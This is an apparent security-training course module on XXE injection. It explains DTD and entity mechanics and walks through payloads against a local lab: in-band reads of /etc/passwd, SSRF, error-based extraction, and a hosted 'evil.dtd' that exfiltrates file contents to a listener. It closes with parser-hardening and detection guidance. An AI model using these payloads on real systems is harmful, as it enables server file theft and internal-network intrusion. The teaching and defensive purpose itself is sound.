# XML External Entities (XXE)

Course: WEB-200 (Web Attacks with Kali Linux) · Module 08 · Level 200 (OSWA)

> XML External Entity (XXE) injection is what happens when an application parses attacker-influenced
> XML with a parser that still honours a 1998-era feature: the ability for a document to **define its
> own entities and pull in external resources by URI**. The attacker does not break the parser — they
> feed it perfectly valid XML that *tells* the parser to open a local file, make an outbound network
> request, or reach into its own configuration, and the parser obediently does so with the server's
> privileges. XXE therefore sits at the intersection of two bugs you have already met: it is a
> **file-read primitive** like directory traversal (Module 07), and because an entity's URI can be an
> `http://` URL it is also a **request-forgery primitive** like SSRF (Module 10). What is unique here
> — and what this module focuses on — is the **XML-specific machinery** that gets you there: DTDs,
> internal vs. external entities, parameter entities, and the external-DTD dance that turns a *blind*
> parser into an out-of-band exfiltration channel. Everything is demonstrated against a pinned,
> intentionally vulnerable local app plus a listener you control, entirely on `localhost`.

## Learning objectives

By the end of this module you can:

1. Explain the XML and DTD constructs XXE abuses — elements, the `DOCTYPE`/DTD, **internal** vs.
   **external** general entities, and **parameter** entities — and state exactly which parser
   setting (external-entity resolution, DTD loading, network access) each attack depends on.
2. Run a repeatable **discovery methodology**: recognise XML on the wire (content types, file
   uploads, SOAP/REST bodies), prove entity expansion with a harmless **internal** entity, then
   escalate to an **external** entity.
3. Exploit **in-band (classic)** XXE to read a local file whose contents are reflected in the
   response, and relate the primitive to directory traversal.
4. Exploit XXE where the file is *not* reflected: **error-based** extraction (force the file into a
   parser error message) and **blind out-of-band (OOB)** exfiltration via a **malicious external
   DTD** hosted on a listener you control.
5. Turn XXE into **SSRF** — make the server issue requests to an address of your choosing — and
   explain how this chains with Module 10.
6. Describe the related vectors conceptually — **XInclude**, and XXE delivered through **file
   uploads** (SVG, DOCX/OOXML, SOAP) — and when each applies.
7. Specify the **defences** that actually stop XXE: disabling DTD/external-entity processing, safe
   per-language parser configuration, input validation, egress filtering, and the log/WAF signatures
   that reveal an attempt.

## Background

### XML in sixty seconds

XML (eXtensible Markup Language) encodes a tree of named **elements** with attributes and text:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<catalog>
  <product id="42">
    <name>Widget</name>
    <price>9.99</price>
  </product>
</catalog>
```

XML is still everywhere a browser-centric assessor might not look first: SOAP web services, SAML
assertions, RSS/Atom feeds, sitemaps, XML-RPC, SVG images, and the Office Open XML formats
(`.docx`, `.xlsx`, `.pptx` are ZIP archives full of XML). Any endpoint that accepts one of these is
an XXE candidate.

### The DTD and entities — the feature that bites

Before the `<catalog>` root, a document may declare a **Document Type Definition (DTD)** in a
`DOCTYPE`. The DTD's original job was validation, but it also lets a document define **entities** —
named macros the parser expands wherever they are referenced.

```xml
<!DOCTYPE catalog [
  <!ENTITY company "ACME Corp">      <!-- an INTERNAL general entity -->
]>
<catalog><vendor>&company;</vendor></catalog>
```

`&company;` expands to `ACME Corp`. That is harmless. The danger is the **external** form, where the
entity's value is not a literal string but a **`SYSTEM` identifier (a URI)** that the parser
dereferences:

```xml
<!DOCTYPE catalog [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">   <!-- an EXTERNAL general entity -->
]>
<catalog><vendor>&xxe;</vendor></catalog>
```

Now `&xxe;` expands to **the contents of `/etc/passwd`**. The same mechanism accepts
`http://`/`https://` URIs, so an external entity is equally a way to make the server perform a
request. The URI handlers available depend on the parsing library and its build (libxml2 commonly
exposes `file`, `http`, `https`, and — historically dangerous — PHP's `expect://`, `php://`, etc.).

```
                ┌──────────────────── the XXE decision tree ────────────────────┐
                │                                                                │
  attacker XML ─┤ Does the parser load the DOCTYPE/DTD?        no ─► not exploitable via DTD
                │   yes                                                          │
                ├─ Does it resolve EXTERNAL entities?          no ─► internal only (DoS at most)
                │   yes                                                          │
                ├─ Is the entity's content REFLECTED?          yes ─► IN-BAND file read / SSRF
                │   no                                                           │
                ├─ Are verbose PARSER ERRORS returned?         yes ─► ERROR-BASED extraction
                │   no                                                           │
                └─ Can the server reach your listener?         yes ─► BLIND OOB via external DTD
                                                                no  ─► likely a dead end
```

### Internal vs. external, general vs. parameter

Two independent distinctions matter:

- **General entities** are referenced in the document body with `&name;`. They can be *internal*
  (literal value) or *external* (`SYSTEM "uri"`).
- **Parameter entities** are referenced **inside the DTD itself** with `%name;` (note the percent).
  They exist so a DTD can be built from reusable pieces. They are the key to blind XXE: parameter
  entities can be defined in, and referenced from, an **external DTD** you host, which lets you build
  a payload dynamically on the server side and smuggle data back out even when the body never
  reflects anything.

### Why the server, not the browser

Unlike XSS, XXE is a **server-side** vulnerability. The XML is parsed by the application, so the
file read, the SSRF request, and the OOB callback all originate from the **server's** network
position and run with the **server's** file-system privileges. That is what makes a plain
"read a file" bug serious: the file is one the server can read and you cannot (app config, cloud
metadata credentials, `/etc/shadow` on a misconfigured box), and the SSRF reaches internal services
the server can route to and you cannot.

## Technique walkthroughs

All commands below target the local lab (`app` on `http://localhost:8080`, your `oob` listener on
`http://localhost:8000`). Payloads that the **server** fetches use the compose service name
`http://oob:8000/...`; you read the listener from the host at `localhost:8000`. See `lab/README.md`.

### 0. Discovery: is there an XML parser to attack?

You cannot inject entities into JSON. The first job is to find XML on the wire and confirm the parser
expands entities.

- **Spot the content type.** In your proxy, look for requests whose body is XML and whose
  `Content-Type` is `application/xml`, `text/xml`, `application/soap+xml`, or an upload of
  `image/svg+xml`, `.docx`, `.xlsx`. A JSON endpoint will sometimes *also* accept XML if you flip
  the `Content-Type` and resend an equivalent XML body — always try it.
- **Prove expansion with an internal entity first** (safe, no external access, no DoS):

  ```bash
  curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
    --data-binary '<?xml version="1.0"?>
  <!DOCTYPE catalog [ <!ENTITY probe "ENTITY-EXPANSION-WORKS"> ]>
  <catalog><product><name>&probe;</name></product></catalog>'
  ```

  If the response echoes `ENTITY-EXPANSION-WORKS`, the parser expands internal entities. That is your
  green light — the only question left is whether *external* entities are also enabled.

> **DoS caution — do NOT do this to anything you do not own.** The "billion laughs" attack
> (nested internal entities expanding exponentially) proves entity processing but can exhaust
> memory. Use the single-expansion probe above to confirm the feature; never fire an expansion bomb
> at a shared or third-party target.

### 1. Classic in-band XXE — local file read

When the entity's value is reflected in the response, you read files directly. This is directory
traversal's cousin: same "read an arbitrary local file" outcome, different delivery (an entity URI
instead of a `../../` path).

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<catalog><product><name>&xxe;</name></product></catalog>'
```

Expected: the response contains `root:x:0:0:...`. Point the same entity at an app secret
(`file:///opt/app/secret/local.txt`) to retrieve the planted flag.

**Gotcha — special characters.** `file://` reads are raw bytes. If the file contains `<`, `&`, or
`]]>`, those characters are illegal in the element context and the parse breaks. The robust fix is to
wrap the read in a **`CDATA`** section built from **parameter entities in an external DTD**, or to
read the file through PHP's `php://filter` with a base64 encoder (`php://filter/convert.base64-encode/
resource=...`) so the content is safe to carry. For simple, single-line files (as in this lab) the
direct read is enough.

### 2. XXE as SSRF

Swap the `file://` URI for an `http://` URL and the server makes the request for you:

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY ssrf SYSTEM "http://oob:8000/ssrf-probe"> ]>
<catalog><product><name>&ssrf;</name></product></catalog>'
```

The body of whatever the server fetched is expanded into `&ssrf;` and reflected (in-band SSRF), and
the request itself lands in your listener log (blind SSRF proof). In a real engagement this is how
XXE reaches cloud metadata endpoints, internal admin panels, and unauthenticated internal APIs — the
full SSRF attack surface from Module 10, reached through an XML parser. (XML entity SSRF is often
*more* limited than a true SSRF: many parsers only accept a clean response or only perform `GET`, and
non-XML responses may error. Treat it as a request primitive, not a general HTTP client.)

### 3. Error-based extraction (file not reflected, but errors are verbose)

Many endpoints parse XML but never echo your data. If they return **parser error messages**, you can
coerce the file's contents *into* an error. Host this external DTD on your listener as `err.dtd`:

```dtd
<!ENTITY % file SYSTEM "file:///opt/app/secret/error.txt">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
```

Reading it line by line: `%file` captures the target file. `%eval` is a parameter entity whose
*value is itself a parameter-entity declaration* — the `&#x25;` is a numeric-character-reference for
`%`, needed because a bare `%` inside a DTD markup declaration is not allowed. Expanding `%eval`
defines `%err` as an external entity pointing at a **path that does not exist**, with the file's
contents spliced into the path. Expanding `%err` makes the parser try to load that bogus path and
**fail**, and the failure message contains the path — i.e. the file contents. Trigger it:

```bash
curl -s -X POST http://localhost:8080/api/import -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY % remote SYSTEM "http://oob:8000/err.dtd"> %remote; ]>
<catalog><product><name>x</name></product></catalog>'
```

Expected response: `... failed to load external entity "file:///nonexistent/WEB200-XXE-ERROR-..."`.
The secret is right there in the error string. (With libxml2 the failed external-entity load is a
*warning*, not a fatal error; verbose apps surface it anyway — the lab app does, as a real one with
sloppy error handling would.)

### 4. Blind out-of-band (OOB) exfiltration via an external DTD

The hardest and most important case: the endpoint parses XML, reflects nothing, and hides errors —
**blind**. If the server can reach a host you control, you exfiltrate over the network. Host this as
`evil.dtd`:

```dtd
<!ENTITY % file SYSTEM "file:///opt/app/secret/oob.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://oob:8000/collect?x=%file;'>">
%eval;
%exfil;
```

`%file` captures the target; `%eval` builds `%exfil` as a request to **your** listener with the file
contents in the query string; expanding `%exfil` makes the server send it. The in-band payload just
pulls in your DTD:

```bash
curl -s -X POST http://localhost:8080/api/subscribe -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE data [ <!ENTITY % remote SYSTEM "http://oob:8000/evil.dtd"> %remote; ]>
<data>hi</data>'
```

The HTTP response says only `Subscription received`, but your listener logs
`GET /collect?x=WEB200-XXE-OOB-...`. That inbound value is the exfiltrated secret.

```
   YOUR curl ──POST /api/subscribe──► app (:8080)
                                       │ 1. parses XML, sees %remote
                                       │ 2. fetches ──► oob:8000/evil.dtd  (your DTD)
                                       │ 3. %file reads file:///opt/app/secret/oob.txt
                                       │ 4. builds %exfil = GET oob:8000/collect?x=<contents>
                                       └ 5. fetches ──► oob:8000/collect?x=SECRET   ◄── you read this
```

**Why parameter entities and an external DTD?** Most parsers forbid a parameter entity reference
*within* another markup declaration in the **internal** subset (the DTD inside the document). Moving
the clever part into an **external** DTD sidesteps that restriction — which is exactly why blind XXE
almost always needs a hosted DTD rather than a self-contained payload. For files with newlines, wrap
the read so the value survives a URL; a one-line secret (this lab) goes straight into the query.

### 5. XInclude (no DOCTYPE allowed? include anyway)

Sometimes you control only *part* of a larger XML document and cannot add a `DOCTYPE` — a common
situation with SOAP, where the server wraps your data in its own envelope. **XInclude** lets you pull
in a resource without any entity declaration, as long as the parser has XInclude processing on:

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

`parse="text"` is important — it includes the file as text rather than trying to parse it as XML.

### 6. XXE through file uploads (conceptual)

Anywhere a file that *contains* XML is parsed server-side, the XXE is in the file:

- **SVG.** SVG is XML. An image-upload or avatar feature that renders/rasterises SVG server-side
  (e.g. via ImageMagick, rsvg, Batik) can be fed an SVG carrying a `DOCTYPE` + external entity, with
  the entity value drawn into a `<text>` element and leaked in the rendered image or an error.
- **DOCX / XLSX / PPTX (OOXML).** These are ZIP archives of XML parts (`word/document.xml`,
  `[Content_Types].xml`, …). Unzip, inject a `DOCTYPE`/external entity into one of the XML parts,
  re-zip, and upload to a server that parses the office file (document converters, resume parsers,
  invoice importers).
- **SOAP / XML-RPC.** The request *is* XML. Inject into the SOAP body or an `xsi:` attribute. If a
  `DOCTYPE` on the whole envelope is stripped, fall back to XInclude.

These share one root cause with the lab app: an XML parser with external-entity/DTD processing left
on. The lab demonstrates the core primitive against a JSON-ish API so you can iterate fast; the
upload vectors are the same payload delivered in a different wrapper.

## Tools reference

| Tool | Role in XXE work | One-line example |
|------|------------------|------------------|
| **Burp Suite / ZAP** | Intercept, spot XML content types, replay payloads in Repeater | Send the XML request to Repeater, edit the `DOCTYPE`, resend |
| **`curl`** | Fire raw XML bodies from the shell | `curl -X POST url -H 'Content-Type: application/xml' --data-binary @payload.xml` |
| **Python `http.server`** | Your OOB listener + DTD host (provided as `lab/listener/listener.py`) | `python3 listener.py 8000 ./www` |
| **Burp Collaborator / interactsh** | Catch OOB callbacks when you have no routable listener of your own | Use the generated hostname as the `SYSTEM` URL target |
| **`xxeserv` / custom DTD host** | Serve malicious DTDs and log hits | any static HTTP server over a directory of `.dtd` files |
| **`php://filter`** (target-side) | Base64-encode a file so binary/`<`-laden content survives the read | `php://filter/convert.base64-encode/resource=/etc/passwd` |
| **`zip`/`unzip`** | Build malicious OOXML/DOCX uploads | `unzip doc.docx`, edit `word/document.xml`, `zip -r evil.docx .` |
| **Burp *XXE* / dotdotpwn-style** scanners | Flag candidate endpoints at scale | assistive only — confirm by hand |

Burp Suite Professional's active scanner detects many XXE cases automatically (including OOB via its
Collaborator). Treat automated findings as leads and reproduce them manually — that reproduction is
the reportable evidence.

## Common pitfalls

- **Forgetting the `DOCTYPE`.** No `DOCTYPE`, no DTD, no entity declarations. If you cannot add one
  (SOAP envelope), switch to XInclude.
- **Testing external entities first.** Always confirm plain *internal* entity expansion before you
  reach for `file://`/`http://`. It separates "parser doesn't expand entities at all" from "external
  entities specifically are disabled", which point at different root causes and fixes.
- **Payload fetched from the wrong network position.** The *server* dereferences `SYSTEM` URIs, so
  the URL must be reachable *from the server*. In this lab that means `http://oob:8000`, not
  `http://localhost:8000` (which, from inside the app container, is the app itself).
- **File content breaks the XML.** A raw `file://` read of a file containing `<`, `&`, or `]]>`
  derails the parse. Use CDATA wrapping or `php://filter` base64; for OOB, remember newlines cannot
  sit in a URL — encode or line-split.
- **Parameter-entity rules.** `%`-references are illegal inside a markup declaration in the internal
  subset, and you need `&#x25;` to write a literal `%` inside an entity value. This is why blind XXE
  lives in an external DTD. Getting this wrong yields a "PEReferences forbidden" / malformed-DTD
  error, not a callback.
- **Assuming reflection.** If `&xxe;` does not come back, do not conclude "not vulnerable" — escalate
  to error-based, then to blind OOB. Many real XXEs are blind.
- **Firing an entity-expansion bomb at a live target.** It is a denial-of-service. Prove the feature
  with a single expansion only, and only on systems you are authorised to test.

## Detection and mitigation

XXE is one of the few web classes with a **complete, universal fix**: stop the parser from processing
DTDs and external entities. Everything else is defence in depth.

### Primary fix — disable DTDs / external entities at the parser

If the application has no legitimate need for a DTD (almost none do), reject documents that contain
one. Where the library supports it, `disallow-doctype-decl` is the single strongest control: it
rejects any XML with a `DOCTYPE`, which kills entity-based XXE outright.

Safe configuration by stack:

- **Python.** Do not hand-tune `lxml`/`xml.sax` flags — use **`defusedxml`** (`defusedxml.lxml`,
  `defusedxml.ElementTree`), which ships XXE/entity-bomb-safe parsers. If you must use `lxml`
  directly, build the parser with `resolve_entities=False, no_network=True, load_dtd=False`
  (the exact inverse of the lab's deliberately vulnerable `resolve_entities=True, load_dtd=True,
  no_network=False`).
- **Java.** On `DocumentBuilderFactory`/`SAXParserFactory`/`XMLInputFactory`, set
  `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`; also disable
  `external-general-entities` and `external-parameter-entities`, and set
  `XMLConstants.FEATURE_SECURE_PROCESSING`. For StAX set
  `XMLInputFactory.SUPPORT_DTD` and `IS_SUPPORTING_EXTERNAL_ENTITIES` to `false`.
- **PHP.** Modern libxml (≥ 2.9) disables external entity loading by default; do **not** re-enable
  it with `libxml_disable_entity_loader(false)`, and avoid `LIBXML_NOENT`/`LIBXML_DTDLOAD`.
- **.NET.** Use `XmlReader` with `DtdProcessing = DtdProcessing.Prohibit` (default on modern
  frameworks); never set a resolving `XmlResolver` on untrusted input.
- **Node.js.** Prefer parsers that do not resolve external entities (`fast-xml-parser`, `xml2js`
  with entity processing off); avoid `libxmljs` with `noent`/`dtdload`.

### Secondary controls (defence in depth)

- **Input validation / schema.** Validate against a strict schema (XSD) and reject documents with a
  `DOCTYPE` before parsing. Prefer JSON where XML is not actually required.
- **Egress filtering.** The OOB and SSRF variants need the server to open an outbound connection.
  Default-deny egress from app servers, and block them from reaching cloud metadata
  (`169.254.169.254`) and internal ranges — the same control that blunts Module 10's SSRF. This does
  not fix the file-read, but it neutralises blind exfiltration and XXE-SSRF.
- **Least privilege.** Run the app as an unprivileged user so `file://` reads cannot reach
  `/etc/shadow`, private keys, or other users' data.
- **Patch the stack.** The dangerous defaults lived in old library versions; keep the XML library and
  runtime current.

### Detection — logs and WAF signatures

- **Application/parser logs.** `failed to load external entity`, `PEReferences forbidden`, DTD-load
  warnings, and spikes in XML parse errors are strong XXE-attempt indicators — especially the
  error-based payloads, which *rely* on generating them.
- **Request inspection / WAF.** Flag XML bodies containing `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`,
  `PUBLIC`, `<xi:include`, or the `file://`, `php://`, `expect://`, `jar://`, `gopher://` schemes.
  Treat these as high-signal in any `application/xml`, `text/xml`, `application/soap+xml`, or
  `image/svg+xml` body, and in uploaded OOXML parts. Signatures are evadable (encodings, whitespace,
  UTF-16, parameter-entity indirection) so they are a tripwire, not the fix.
- **Egress / network.** An app server making an unexpected outbound `GET` — particularly to an
  external host, an internal-only service, or `169.254.169.254` — correlated in time with an XML
  request is the OOB/SSRF variant in action. Alert on app servers initiating connections they never
  normally make.
- **Honeytokens.** A planted secret whose only legitimate reader is the server (a fake credential in
  a config file) that suddenly appears in an outbound request is high-fidelity evidence of
  exfiltration.

## Key takeaways

- XXE is a server-side bug born from a legacy XML feature: a document can declare **entities** that
  resolve to **external URIs**, and a misconfigured parser dereferences them with the server's
  privileges.
- It is simultaneously a **file-read** primitive (cf. directory traversal, Module 07) and a
  **request-forgery** primitive (cf. SSRF, Module 10). The XML-specific part is the **DTD/entity
  machinery** — internal vs. external entities and, crucially, **parameter entities** in an external
  DTD.
- Methodology: find XML → prove internal-entity expansion → try external (in-band) → if not
  reflected, go **error-based** → if errors are hidden, go **blind OOB via an external DTD** on a
  listener you control.
- The `SYSTEM` URI is dereferenced *by the server*, so OOB payloads must target a host the server can
  reach; blind XXE needs parameter entities and a hosted DTD because of where `%`-references are
  legal.
- The authoritative fix is to **disable DTD and external-entity processing** (e.g. `defusedxml`,
  `disallow-doctype-decl`); egress filtering, least privilege, and schema validation are
  defence in depth.

## Further reading

- OWASP, *XML External Entity (XXE) Prevention Cheat Sheet* and *XML External Entity (XXE) Processing*
  (owasp.org).
- OWASP Web Security Testing Guide — *Testing for XML Injection* (WSTG-INPV-07).
- W3C, *Extensible Markup Language (XML) 1.0* — §4 Physical Structures (entities, parameter
  entities, external entities).
- W3C, *XML Inclusions (XInclude) Version 1.0*.
- MITRE: CWE-611 *Improper Restriction of XML External Entity Reference*; CWE-827 *Improper Control
  of Document Type Definition*; CAPEC-221 *XML External Entities Blowup*.
- MITRE ATT&CK: T1190 *Exploit Public-Facing Application* (XXE is a common instance).
- libxml2 parser options documentation (`XML_PARSE_NOENT`, `XML_PARSE_DTDLOAD`, `XML_PARSE_NONET`);
  Python `defusedxml` project documentation.
